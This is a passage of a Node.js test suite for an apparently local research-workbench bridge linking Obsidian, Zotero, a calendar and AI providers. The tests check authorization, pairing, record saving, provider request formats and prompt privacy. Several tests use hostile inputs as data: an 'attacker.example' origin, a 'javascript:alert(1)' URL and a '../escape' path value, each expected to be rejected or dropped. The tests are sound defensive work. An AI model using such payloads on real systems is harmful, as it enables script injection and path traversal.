import assert from "node:assert/strict";
import { createServer, request as httpRequest } from "node:http";
import { execFile } from "node:child_process";
import { promisify } from "node:util";
import {
  mkdir,
  mkdtemp,
  readFile,
  readdir,
  realpath,
  rm,
  stat,
  utimes,
  writeFile,
} from "node:fs/promises";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import {
  authorize,
  issuePairingCode,
  openGrantStore,
  rotateBridgeToken,
} from "../bridge/access.mjs";
import { calendarContext, evidenceManifest, invalidReferenceIds } from "../bridge/ai-run.mjs";
import { calendarAdapter, runCalendar } from "../bridge/macos.mjs";
import {
  modelConfig,
  modelRequest,
  modelResponse,
  streamDelta,
  testProviderModel,
} from "../bridge/providers.mjs";
import { deleteRecord, parseRecord, saveRecord } from "../bridge/records.mjs";
import { createBridgeServer, handle } from "../bridge/server.mjs";
import {
  addSubmissionEvent,
  detectSubmissionStatus,
  submissionEmailCandidate,
  syncSubmissionEmails,
  verifySubmissionAttempt,
} from "../bridge/submissions.mjs";
import { searchObsidian } from "../bridge/vault-search.mjs";
import {
  detectPassageSection,
  fulltextIndex,
  itemKeywords,
  normalizeZoteroPassage,
  outlineFromFulltext,
  relevantFulltextExcerpt,
  zoteroItemsByKey,
} from "../bridge/zotero.mjs";
import { compareRecords } from "../shared/records.mjs";
import { readEventStream } from "../shared/sse.mjs";
import {
  CLOSED_RECORD_STATUSES,
  GENERIC_RECORD_STATUSES,
  RECORD_STATUS_OPTIONS,
} from "../shared/constants.mjs";
import { parseActions, systemPrompt } from "../bridge/prompts.mjs";
import { topicTerms } from "../bridge/search-terms.mjs";
import { parseEnv, updateLocalConfig } from "../bridge/local-settings.mjs";
import { createGrantStore, GRANT_IDLE_MS, GRANT_MAX_AGE_MS } from "../bridge/grants.mjs";
import { setupPage } from "../bridge/setup-page.mjs";
import { AI_PROVIDER_DEFINITIONS } from "../shared/constants.mjs";
import {
  manuscriptSectionEntries,
  manuscriptSectionText,
  replaceManuscriptSection,
  sectionBody,
} from "../shared/manuscript-text.mjs";
import { WORKFLOW_CONTRACTS, workflowContract } from "../shared/workflows.mjs";
import { zoteroPassageUrl } from "../shared/zotero.mjs";

const allowedOrigin = "https://workbench.example";
const bridgeToken = "test-token-with-at-least-thirty-two-characters";

function config(vault) {
  return {
    SCHOLARBUDDY_ORIGINS: allowedOrigin,
    OBSIDIAN_VAULT_PATH: vault,
    _activityDirectory: path.join(vault, ".test-activity"),
    _bridgeToken: bridgeToken,
    // The request window and the token budget are process-wide, so a suite with
    // more AI tests than the production ceiling would fail whichever ones
    // happened to run last. The limiter is tested below with its own numbers.
    SCHOLARBUDDY_AI_REQUESTS_PER_10_MIN: "1000",
    SCHOLARBUDDY_AI_DAILY_TOKENS: "10000000",
  };
}

function request(pathname, options = {}) {
  return new Request(`http://127.0.0.1:32145${pathname}`, {
    ...options,
    headers: {
      Origin: allowedOrigin,
      Authorization: `Bearer ${bridgeToken}`,
      ...(options.headers || {}),
    },
  });
}

test("bridge rejects hostile origins and missing pairing tokens before routing", () => {
  const settings = config("/tmp/unused");
  assert.deepEqual(
    authorize(
      new Request("http://127.0.0.1/health", {
        headers: { Origin: "https://attacker.example", Authorization: `Bearer ${bridgeToken}` },
      }),
      settings,
    ),
    { ok: false, status: 403, origin: "", code: "origin_denied" },
  );
  assert.equal(
    authorize(
      new Request("http://127.0.0.1/health", { headers: { Origin: allowedOrigin } }),
      settings,
    ).status,
    401,
  );
  assert.equal(
    authorize(
      new Request("http://127.0.0.1/health", {
        headers: { Origin: allowedOrigin, Authorization: `Bearer ${bridgeToken}` },
      }),
      settings,
    ).ok,
    true,
  );
  assert.equal(
    authorize(
      new Request("http://127.0.0.1/health", {
        headers: { Origin: allowedOrigin, Authorization: `Bearer ${bridgeToken}` },
      }),
      { ...settings, SCHOLARBUDDY_ORIGINS: "*" },
    ).status,
    403,
  );
  assert.equal(
    authorize(
      new Request("http://127.0.0.1/health", {
        headers: { Origin: allowedOrigin, Authorization: `Bearer ${bridgeToken}` },
      }),
      { ...settings, SCHOLARBUDDY_ORIGINS: `${allowedOrigin}/path` },
    ).status,
    403,
  );
});

test("health reports denied origins readably while other routes stay opaque", async () => {
  const settings = config("/tmp/unused");
  const denied = "https://attacker.example";
  const preflight = await handle(
    new Request("http://127.0.0.1/health", {
      method: "OPTIONS",
      headers: { Origin: denied, "Access-Control-Request-Headers": "authorization" },
    }),
    settings,
  );
  assert.equal(preflight.status, 204);
  assert.equal(preflight.headers.get("access-control-allow-origin"), denied);
  const health = await handle(
    new Request("http://127.0.0.1/health", { headers: { Origin: denied } }),
    settings,
  );
  assert.equal(health.status, 403);
  assert.equal(health.headers.get("access-control-allow-origin"), denied);
  assert.equal((await health.json()).code, "origin_denied");
  for (const method of ["GET", "OPTIONS"]) {
    const other = await handle(
      new Request("http://127.0.0.1/state", { method, headers: { Origin: denied } }),
      settings,
    );
    assert.equal(other.status, 403);
    assert.equal(other.headers.get("access-control-allow-origin"), null);
  }
});

test("pairing exchanges one-time codes without exposing the permanent token", async () => {
  const settings = config("/tmp/unused");
  const page = await handle(new Request("http://127.0.0.1:32145/pair"), settings);
  const pageHtml = await page.text();
  assert.equal(page.status, 200);
  assert.doesNotMatch(pageHtml, new RegExp(bridgeToken));
  assert.match(pageHtml, /expires in five minutes/i);

  const code = issuePairingCode(bridgeToken);
  const exchange = () =>
    new Request("http://127.0.0.1:32145/pair/exchange", {
      method: "POST",
      headers: { Origin: allowedOrigin, "Content-Type": "application/json" },
      body: JSON.stringify({ code }),
    });
  const first = await handle(exchange(), settings);
  assert.equal(first.status, 200);
  assert.deepEqual(await first.json(), { token: bridgeToken });

  const replay = await handle(exchange(), settings);
  assert.equal(replay.status, 401);
  assert.equal((await replay.json()).code, "pairing_code_invalid");

  const hostile = await handle(
    new Request("http://127.0.0.1:32145/pair/exchange", {
      method: "POST",
      headers: { Origin: "https://attacker.example", "Content-Type": "application/json" },
      body: JSON.stringify({ code: issuePairingCode(bridgeToken) }),
    }),
    settings,
  );
  assert.equal(hostile.status, 403);
});

test("local setup requires direct navigation and a short-lived same-origin session", async () => {
  const settings = config("/tmp/unused");
  const blocked = await handle(
    new Request("http://127.0.0.1:32145/setup", {
      headers: { Origin: "https://attacker.example" },
    }),
    settings,
  );
  assert.equal(blocked.status, 403);

  const page = await handle(
    new Request("http://127.0.0.1:32145/setup?return=https%3A%2F%2Fworkbench.example"),
    settings,
  );
  const source = await page.text();
  const session = source.match(/"session":"([A-Za-z0-9_-]+)"/)?.[1];
  assert.equal(page.status, 200);
  assert.ok(session);
  assert.doesNotMatch(source, new RegExp(bridgeToken));
  assert.match(page.headers.get("content-security-policy"), /connect-src 'self'/);

  const state = await handle(
    new Request("http://127.0.0.1:32145/setup/state", {
      headers: { Origin: "http://127.0.0.1:32145", "X-ScholarBuddy-Setup": session },
    }),
    settings,
  );
  assert.equal(state.status, 200);
  const hostile = await handle(
    new Request("http://127.0.0.1:32145/setup/state", {
      headers: { Origin: "https://attacker.example", "X-ScholarBuddy-Setup": session },
    }),
    settings,
  );
  assert.equal(hostile.status, 401);
});

test("local settings updates preserve comments and protect the file", async () => {
  const directory = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-settings-"));
  const file = path.join(directory, ".env.local");
  try {
    await writeFile(
      file,
      "# local settings\nOBSIDIAN_VAULT_PATH=/old/path\nOPENAI_MODEL=old-model\n",
    );
    await updateLocalConfig(file, {
      OBSIDIAN_VAULT_PATH: "/Users/Research Vault",
      OPENAI_MODEL: "new-model",
    });
    const source = await readFile(file, "utf8");
    assert.match(source, /^# local settings/m);
    assert.deepEqual(parseEnv(source), {
      OBSIDIAN_VAULT_PATH: "/Users/Research Vault",
      OPENAI_MODEL: "new-model",
    });
    assert.equal((await stat(file)).mode & 0o777, 0o600);
  } finally {
    await rm(directory, { recursive: true, force: true });
  }
});

test("write routes reject simple text/plain requests", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-content-type-"));
  try {
    await assert.rejects(
      handle(
        request("/obsidian/note", {
          method: "POST",
          headers: { "Content-Type": "text/plain" },
          body: JSON.stringify({ title: "attack", content: "must not be written" }),
        }),
        config(vault),
      ),
      (error) => error.status === 415,
    );
    await assert.rejects(readFile(path.join(vault, "ScholarBuddy", "AI Outputs", "attack.md")));
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("AI workflow stops before model execution when a selected source fails", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-retrieval-"));
  try {
    const settings = {
      ...config(vault),
      ZOTERO_LOCAL_URL: "http://127.0.0.1:1",
      DEEPSEEK_API_KEY: "must-not-be-used",
    };
    const response = await handle(
      request("/ai/run", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          provider: "deepseek",
          command: "@ask-knowledge",
          input: "ACL injury",
          sources: { zotero: true, obsidian: false, kbase: false },
        }),
      }),
      settings,
    );
    assert.equal(response.status, 503);
    const body = await response.json();
    assert.equal(body.code, "retrieval_failed");
    assert.equal(body.retrieval.zotero.status, "error");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("AI workflow rejects an unknown provider before retrieving local sources", async () => {
  const responsePromise = handle(
    request("/ai/run", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        provider: "typo-provider",
        command: "@ask-knowledge",
        input: "ACL injury",
        sources: { zotero: true, obsidian: true, kbase: true },
      }),
    }),
    config("/tmp/unused"),
  );
  await assert.rejects(
    responsePromise,
    (error) => error.status === 422 && error.code === "provider_invalid",
  );
});

test("the daily token budget refuses a run before it reaches a provider", async () => {
  const response = await handle(
    request("/ai/run", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({
        provider: "deepseek",
        command: "@ask-knowledge",
        input: "ACL injury",
        sources: { zotero: false, obsidian: false, kbase: false },
      }),
    }),
    {
      ...config("/tmp/unused"),
      DEEPSEEK_API_KEY: "must-not-be-used",
      // Below one reservation, so the budget is spent whatever else has run.
      SCHOLARBUDDY_AI_DAILY_TOKENS: "1000",
    },
  );
  assert.equal(response.status, 429);
  assert.equal((await response.json()).code, "ai_limit");
});

test("health is lightweight and detailed integration checks use status", async () => {
  const response = await handle(request("/health"), config("/path/that/does/not/exist"));
  assert.equal(response.status, 200);
  assert.deepEqual(await response.json(), { bridge: true, paired: true });
});

test("AI providers use their native request and response formats", () => {
  const providers = {
    openai: {
      key: "OPENAI_API_KEY",
      adapter: "responses",
      url: "https://api.openai.com/v1/responses",
      model: "gpt-6.2-sol",
    },
    claude: {
      key: "ANTHROPIC_API_KEY",
      adapter: "anthropic-messages",
      url: "https://api.anthropic.com/v1/messages",
      model: "claude-sonnet-5-5",
    },
    grok: {
      key: "XAI_API_KEY",
      adapter: "responses",
      url: "https://api.x.ai/v1/responses",
      model: "grok-4.7",
    },
    gemini: {
      key: "GEMINI_API_KEY",
      adapter: "gemini-generate-content",
      url: "https://generativelanguage.googleapis.com/v1beta/models/gemini-3.8-flash:generateContent",
      model: "gemini-3.8-flash",
    },
  };
  for (const [provider, expected] of Object.entries(providers)) {
    const target = modelConfig({ [expected.key]: `${provider}-secret` }, provider);
    const request = modelRequest(target, "system rule", "user task", 777);
    const payload = JSON.parse(request.init.body);
    assert.equal(target.adapter, expected.adapter);
    assert.equal(target.model, expected.model);
    assert.equal(request.url, expected.url);
    assert.equal(payload.model || target.model, expected.model);
    assert.equal(request.init.method, "POST");
  }

  const openai = modelConfig({ OPENAI_API_KEY: "secret" }, "openai");
  const openaiRequest = modelRequest(openai, "system rule", "user task", 777);
  assert.equal(openaiRequest.init.headers.Authorization, "Bearer secret");
  assert.deepEqual(JSON.parse(openaiRequest.init.body), {
    model: "gpt-6.2-sol",
    instructions: "system rule",
    input: "user task",
    max_output_tokens: 777,
  });
  assert.deepEqual(
    modelResponse(openai, {
      output: [{ content: [{ type: "output_text", text: "OpenAI result" }] }],
      usage: { total_tokens: 12 },
    }),
    { output: "OpenAI result", usage: { total_tokens: 12 } },
  );

  const claude = modelConfig({ ANTHROPIC_API_KEY: "secret" }, "claude");
  const claudeRequest = modelRequest(claude, "system rule", "user task", 777);
  assert.equal(claudeRequest.init.headers["x-api-key"], "secret");
  assert.equal(claudeRequest.init.headers["anthropic-version"], "2023-06-01");
  assert.deepEqual(JSON.parse(claudeRequest.init.body).messages, [
    { role: "user", content: "user task" },
  ]);
  assert.deepEqual(
    modelResponse(claude, {
      content: [{ type: "text", text: "Claude result" }],
      usage: { input_tokens: 4, output_tokens: 5 },
    }),
    { output: "Claude result", usage: { input_tokens: 4, output_tokens: 5, total_tokens: 9 } },
  );

  const grok = modelConfig({ XAI_API_KEY: "secret" }, "grok");
  assert.equal(
    modelRequest(grok, "system rule", "user task", 777).init.headers.Authorization,
    "Bearer secret",
  );
  assert.equal(
    modelResponse(grok, { output: [{ content: [{ type: "output_text", text: "Grok result" }] }] })
      .output,
    "Grok result",
  );

  const gemini = modelConfig({ GEMINI_API_KEY: "secret" }, "gemini");
  const geminiRequest = modelRequest(gemini, "system rule", "user task", 777);
  assert.equal(geminiRequest.init.headers["x-goog-api-key"], "secret");
  assert.deepEqual(JSON.parse(geminiRequest.init.body).systemInstruction, {
    parts: [{ text: "system rule" }],
  });
  assert.deepEqual(
    modelResponse(gemini, {
      candidates: [{ content: { parts: [{ text: "Gemini result" }] } }],
      usageMetadata: { totalTokenCount: 11 },
    }),
    { output: "Gemini result", usage: { totalTokenCount: 11, total_tokens: 11 } },
  );
});

test("the local setup tests an exact unsaved model without changing its saved configuration", async () => {
  let received;
  const provider = createServer(async (incoming, outgoing) => {
    let body = "";
    for await (const chunk of incoming) body += chunk;
    received = {
      authorization: incoming.headers.authorization,
      body: JSON.parse(body),
    };
    outgoing.writeHead(200, { "Content-Type": "application/json" });
    outgoing.end('{"choices":[{"message":{"content":"OK"}}]}');
  });
  await new Promise((resolve) => provider.listen(0, "127.0.0.1", resolve));
  const saved = {
    DEEPSEEK_API_KEY: "saved-secret",
    DEEPSEEK_BASE_URL: `http://127.0.0.1:${provider.address().port}`,
    DEEPSEEK_MODEL: "saved-model",
  };
  try {
    const result = await testProviderModel(saved, {
      provider: "deepseek",
      apiKey: "transient-secret",
      model: "next-model",
    });
    assert.deepEqual(result, { provider: "deepseek", model: "next-model" });
    assert.equal(received.authorization, "Bearer transient-secret");
    assert.equal(received.body.model, "next-model");
    assert.equal(received.body.max_tokens, 64);
    assert.deepEqual(saved, {
      DEEPSEEK_API_KEY: "saved-secret",
      DEEPSEEK_BASE_URL: `http://127.0.0.1:${provider.address().port}`,
      DEEPSEEK_MODEL: "saved-model",
    });
  } finally {
    provider.close();
  }
});

test("the local setup exposes a model availability test", () => {
  const source = setupPage("session", "https://workbench.example");
  assert.match(source, /data-action="test"[^>]*>Test model</);
  assert.match(source, /\/setup\/test\/provider/);
  assert.match(source, /does not save your changes/);
});

test("AI notes never overwrite a prior save", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-ai-notes-"));
  try {
    const options = {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ title: "result explain", content: "evidence-backed draft" }),
    };
    const first = await (await handle(request("/obsidian/note", options), config(vault))).json();
    const second = await (await handle(request("/obsidian/note", options), config(vault))).json();
    assert.notEqual(first.path, second.path);
    assert.equal(await readFile(path.join(vault, first.path), "utf8"), "evidence-backed draft\n");
    assert.equal(await readFile(path.join(vault, second.path), "utf8"), "evidence-backed draft\n");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("Obsidian records save atomically, detect stale updates, and archive history", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-history-"));
  try {
    const first = await saveRecord(config(vault), "projects", {
      id: "PRJ-test",
      title: "First title",
      description: "v1",
    });
    const second = await saveRecord(config(vault), "projects", {
      ...first,
      title: "Second title",
      description: "v2",
    });
    await assert.rejects(
      saveRecord(config(vault), "projects", { id: first.id, title: "Missing version" }),
      (error) => error.status === 428 && error.code === "version_required",
    );
    await assert.rejects(
      saveRecord(config(vault), "projects", { ...first, title: "Stale title" }),
      (error) => error.status === 409,
    );
    const current = parseRecord(
      await readFile(path.join(vault, "ScholarBuddy", "projects", "PRJ-test.md"), "utf8"),
      "PRJ-test",
    );
    assert.equal(current.title, "Second title");
    assert.equal(current.description, "v2");
    assert.equal(current.updatedAt, second.updatedAt);
    assert.equal(first.version, 1);
    assert.equal(second.version, 2);
    const history = await readdir(
      path.join(vault, "ScholarBuddy", ".history", "projects", "PRJ-test"),
    );
    assert.equal(history.length, 1);
    assert.match(
      await readFile(
        path.join(vault, "ScholarBuddy", ".history", "projects", "PRJ-test", history[0]),
        "utf8",
      ),
      /First title/,
    );
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("record mutations serialize same-version writers instead of losing an update", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-record-race-"));
  try {
    const first = await saveRecord(config(vault), "projects", {
      id: "PRJ-race",
      title: "Initial",
    });
    const results = await Promise.allSettled([
      saveRecord(config(vault), "projects", { ...first, title: "Writer A" }),
      saveRecord(config(vault), "projects", { ...first, title: "Writer B" }),
    ]);
    assert.equal(results.filter((result) => result.status === "fulfilled").length, 1);
    assert.equal(
      results.filter(
        (result) => result.status === "rejected" && result.reason?.code === "version_conflict",
      ).length,
      1,
    );
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("permanent deletion removes both the live record and every history version", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-permanent-delete-"));
  try {
    const first = await saveRecord(config(vault), "projects", {
      id: "PRJ-delete",
      title: "First",
    });
    const second = await saveRecord(config(vault), "projects", { ...first, title: "Second" });
    await assert.rejects(
      deleteRecord(config(vault), "projects", second.id, first.version, first.contentHash),
      (error) => error.status === 409 && error.code === "version_conflict",
    );
    const result = await deleteRecord(
      config(vault),
      "projects",
      second.id,
      second.version,
      second.contentHash,
    );
    assert.deepEqual(result, { deleted: true, id: second.id, historyPurged: true });
    await assert.rejects(
      stat(path.join(vault, "ScholarBuddy", "projects", "PRJ-delete.md")),
      (error) => error.code === "ENOENT",
    );
    await assert.rejects(
      stat(path.join(vault, "ScholarBuddy", ".history", "projects", "PRJ-delete")),
      (error) => error.code === "ENOENT",
    );
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("the record boundary rejects malformed stored types and drops legacy executable URLs", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-record-schema-"));
  const folder = path.join(vault, "ScholarBuddy", "passages");
  try {
    await mkdir(folder, { recursive: true });
    await writeFile(
      path.join(folder, "PASS-safe.md"),
      '---\ntitle: "Safe passage"\ncollection: "passages"\nattachmentKey: "PDF1"\nzoteroUrl: "javascript:alert(1)"\ncustomPluginData: {"color":"blue"}\n---\n',
    );
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state.passages[0].zoteroUrl, undefined);
    assert.deepEqual(state.passages[0].customPluginData, { color: "blue" });
    const updated = await saveRecord(config(vault), "passages", {
      ...state.passages[0],
      title: "Updated passage",
    });
    assert.deepEqual(updated.customPluginData, { color: "blue" });
    await writeFile(
      path.join(folder, "PASS-bad.md"),
      '---\ntitle: {"unexpected":true}\ncollection: "passages"\n---\n',
    );
    const after = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.deepEqual(
      after.passages.map((item) => item.id),
      ["PASS-safe"],
    );
    assert.deepEqual(after.invalid, [
      { collection: "passages", file: "PASS-bad.md", reason: "title must be a string." },
    ]);
    // The write boundary is unchanged: what a read tolerates, a save still refuses.
    await assert.rejects(
      saveRecord(config(vault), "passages", { title: { unexpected: true } }),
      (error) => error.status === 422,
    );
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("one unreadable note is reported on its own instead of emptying the workbench", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-record-isolation-"));
  const folder = path.join(vault, "ScholarBuddy", "operations");
  try {
    const good = await saveRecord(config(vault), "operations", {
      title: "Ethics renewal",
      dueDate: "2026-11-01",
    });
    const project = await saveRecord(config(vault), "projects", { title: "Load monitoring" });
    await writeFile(
      path.join(folder, "OPS-HANDMADE.md"),
      "---\ntitle: Budget report\ndueDate: next friday\n---\n",
    );
    // A sync-conflict copy is not a record any save or delete could address.
    await writeFile(
      path.join(folder, `${good.id} (conflicted copy).md`),
      "---\ntitle: Ethics renewal\n---\n",
    );
    const response = await handle(request("/workbench/state"), config(vault));
    assert.equal(response.status, 200);
    const state = await response.json();
    assert.deepEqual(
      state.operations.map((item) => item.id),
      [good.id],
    );
    assert.deepEqual(
      state.projects.map((item) => item.id),
      [project.id],
    );
    const copy = `${good.id} (conflicted copy).md`;
    assert.ok(state.invalid.every((item) => item.collection === "operations"));
    const reasons = Object.fromEntries(state.invalid.map((item) => [item.file, item.reason]));
    assert.deepEqual(Object.keys(reasons).sort(), ["OPS-HANDMADE.md", copy].sort());
    assert.equal(reasons["OPS-HANDMADE.md"], "dueDate must be a valid date.");
    assert.match(reasons[copy], /Rename the file/);
    // The note that loaded is still editable, and nothing touched the ones that did not.
    const [loaded] = state.operations;
    assert.equal((await saveRecord(config(vault), "operations", loaded)).version, 2);
    assert.match(await readFile(path.join(folder, "OPS-HANDMADE.md"), "utf8"), /next friday/);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("a note rewritten in YAML's own spelling loads as the same record", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-record-yaml-"));
  const folder = path.join(vault, "ScholarBuddy", "reading-queue");
  try {
    await mkdir(folder, { recursive: true });
    // What Obsidian's property editor leaves behind: unquoted scalars, a block
    // list, and a flow list where the Bridge had written JSON.
    await writeFile(
      path.join(folder, "READ-YAML.md"),
      [
        "---",
        "title: Session RPE validity",
        "year: 2024",
        "version: 3",
        "creators:",
        "  - Ann Lee",
        '  - "Bo Chen"',
        "zoteroTags: [hrv, load monitoring]",
        "tags:",
        "  - sports",
        "  - hrv",
        "---",
        "",
        "notes",
        "",
      ].join("\n"),
    );
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.deepEqual(state.invalid, []);
    const [record] = state["reading-queue"];
    assert.equal(record.year, "2024");
    assert.equal(record.version, 3);
    assert.deepEqual(record.creators, ["Ann Lee", "Bo Chen"]);
    assert.deepEqual(record.zoteroTags, ["hrv", "load monitoring"]);
    assert.deepEqual(record.tags, ["sports", "hrv"]);
    assert.equal(record.description, "notes");
    // A list a plugin added stays a list after ScholarBuddy saves the note.
    await saveRecord(config(vault), "reading-queue", { ...record, status: "Reading" });
    const written = await readFile(path.join(folder, "READ-YAML.md"), "utf8");
    assert.match(written, /^tags: \["sports","hrv"\]$/m);
    assert.match(written, /^creators: \["Ann Lee","Bo Chen"\]$/m);
    assert.match(written, /^year: "2024"$/m);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("a damaged workspace pointer does not fail the load and is rebuilt on save", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-workspace-"));
  try {
    const project = await saveRecord(config(vault), "projects", { title: "Thesis", active: true });
    const pointer = path.join(vault, "ScholarBuddy", ".workspace.json");
    await writeFile(pointer, '{"activeProjectId": "PRJ-');
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.deepEqual(
      state.projects.map((item) => [item.id, item.active]),
      [[project.id, false]],
    );
    const saved = await saveRecord(config(vault), "projects", {
      ...state.projects[0],
      active: true,
    });
    assert.equal(saved.active, true);
    assert.deepEqual(JSON.parse(await readFile(pointer, "utf8")), { activeProjectId: project.id });
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("paper issues keep the problem, plan, and response in one record", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-paper-issue-"));
  try {
    const issue = await saveRecord(config(vault), "reviews", {
      title: "Clarify the sampling decision",
      description: "Reviewer 2 asks why this sample was retained.",
      issueKind: "Feedback",
      actionPlan: "Add the exclusion rationale to Methods.",
      resolution: "Methods now names the criterion and affected cases.",
      status: "Resolved",
    });
    assert.equal(issue.issueKind, "Feedback");
    assert.equal(issue.actionPlan, "Add the exclusion rationale to Methods.");
    assert.equal(issue.resolution, "Methods now names the criterion and affected cases.");
    const markdown = await readFile(
      path.join(vault, "ScholarBuddy", "reviews", `${issue.id}.md`),
      "utf8",
    );
    assert.match(markdown, /issueKind: "Feedback"/);
    assert.match(markdown, /actionPlan: "Add the exclusion rationale to Methods\."/);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("Obsidian records validate common fields and keep only one active project", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-record-validation-"));
  try {
    const first = await saveRecord(config(vault), "projects", {
      id: "PRJ-one",
      title: "First",
      active: true,
      progress: 50,
    });
    await assert.rejects(
      saveRecord(config(vault), "projects", { ...first, progress: 101 }),
      (error) => error.status === 422,
    );
    await saveRecord(config(vault), "projects", { id: "PRJ-two", title: "Second", active: true });
    await Promise.all([
      saveRecord(config(vault), "projects", { id: "PRJ-three", title: "Third", active: true }),
      saveRecord(config(vault), "projects", { id: "PRJ-four", title: "Fourth", active: true }),
    ]);
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state.projects.filter((project) => project.active).length, 1);
    assert.equal(state.projects.find((project) => project.active).id, "PRJ-four");
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("research log entries and ideas are ordinary records with their own dates and links", async () => {
  const vault = await mkdtemp(path.join(os.tmpdir(), "scholarbuddy-capture-"));
  try {
    const entry = await saveRecord(config(vault), "journal", {
      title: "Re-ran the GAM",
      description: "The age term is no longer significant once team is included.",
      entryDate: "2026-08-18",
    });
    assert.match(entry.id, /^LOG-/);
    // The body is the entry, so the vault file stays a readable note rather than
    // a record whose content lives in the front matter.
    const file = await readFile(
      path.join(vault, "ScholarBuddy", "journal", `${entry.id}.md`),
      "utf8",
    );
    assert.match(file, /The age term is no longer significant/);
    assert.match(file, /entryDate: "2026-08-18"/);
    await assert.rejects(
      saveRecord(config(vault), "journal", { title: "Bad date", entryDate: "not-a-date" }),
      (error) => error.status === 422,
    );
    const idea = await saveRecord(config(vault), "ideas", { title: "HRV as a mediator" });
    assert.match(idea.id, /^IDEA-/);
    const promoted = await saveRecord(config(vault), "ideas", {
      ...idea,
      status: "Promoted",
      promotedTo: "RQ-1234",
    });
    assert.equal(promoted.promotedTo, "RQ-1234");
    await assert.rejects(
      saveRecord(config(vault), "ideas", { ...promoted, promotedTo: "../escape" }),
      (error) => error.status === 422,
    );
    const state = await (await handle(request("/workbench/state"), config(vault))).json();
    assert.equal(state.journal.length, 1);
    assert.equal(state.ideas.length, 1);
  } finally {
    await rm(vault, { recursive: true, force: true });
  }
});

test("citation validation identifies references missing from the evidence manifest", () => {
  const manifest = { zotero: [{ id: "Z1" }], obsidian: [{ id: "O1" }] };
  assert.deepEqual(invalidReferenceIds("Supported [Z1] [O1], invented [Z9] and [O7].", manifest), [
    "Z9",
    "O7",
  ]);
});

test("calendar context carries the time and the title, and nothing else", () => {
  // The bridge reports UTC, so the fixtures are built from local wall-clock
  // times: the assertions then hold in any zone the workbench runs in.
  const events = [
    {
      id: "B",
      title: "Cafe Cursor Vienna",
      start: new Date(2026, 7, 29, 9, 0).toISOString(),
      end: new Date(2026, 7, 29, 10, 30).toISOString(),
      allDay: false,
      location: "Vienna, Stephansplatz 1",
      notes: "Private note that must not leave the machine",
      calendar: "工作",
    },
    {
      id: "A",
      title: "Data collection at the club",
      start: new Date(2026, 7, 27).toISOString(),
      end: new Date(2026, 7, 28).toISOString(),
      allDay: true,
    },
  ];
  const context = calendarContext(events);
  assert.deepEqual(context, [
    { when: "2026-08-27 (all day)", title: "Data collection at the club" },
    { when: "2026-08-29 09:00–10:30", title: "Cafe Cursor Vienna" },
  ]);
  const serialized = JSON.stringify(context);
  for (const leaked of ["Stephansplatz", "Private note", "工作", "B"])
    assert.doesNotMatch(serialized, new RegExp(leaked), `${leaked} reached the prompt`);
  assert.deepEqual(calendarContext(undefined), []);
  // An event the bridge could not date is dropped rather than sent undated.
  assert.deepEqual(calendarContext([{ title: "Broken", start: "not a date" }]), []);
  assert.equal(
    calendarContext(
      Array.from({ length: 40 }, (_, index) => ({
        title: "x",
        start: new Date(2026, 7, 27, 8, index).toISOString(),
        allDay: true,
      })),
    ).length,
    20,
  );
});

test("Zotero tags become subject keywords without the workflow markers", () => {
  assert.deepEqual(
    itemKeywords([{ tag: "/done" }, { tag: "⭐⭐⭐⭐" }, { tag: "⛔ No DOI found" }]),
    [],
  );
  // A bilingual tag repeats the English term after a run of spaces, and the
  // term itself is usually filed separately as well.
  assert.deepEqual(
    itemKeywords([
      { tag: "analytics" },
      { tag: "analytics\u00a0\u00a0分析/数据分析" },
      { tag: "Analytics" },
      { tag: "Hawk-Eye" },
    ]),
    ["analytics", "Hawk-Eye"],
  );
  // \w is ASCII-only in JavaScript, so a keyword in any other script has to be
  // matched by a Unicode property escape or it is dropped as a symbol.
  assert.deepEqual(itemKeywords([{ tag: "Übertraining" }, { tag: "足球" }, { tag: "Éire" }]), [
    "Übertraining",
    "足球",
    "Éire",
  ]);
  assert.equal(itemKeywords(Array.from({ length: 20 }, (_, i) => `term${i}`)).length, 8);
  assert.deepEqual(itemKeywords(undefined), []);
});

test("only exact excerpts receive citable evidence IDs", () => {
  const manifest = evidenceManifest({
    query: "sprint effect",
    retrievedAt: "2026-08-24T10:00:00.000Z",
    zotero: [
      {
        key: "WITH-TEXT",
        title: "Measured result",
        creators: ["A. Author"],
        year: "2025",
        doi: "",
        url: "",
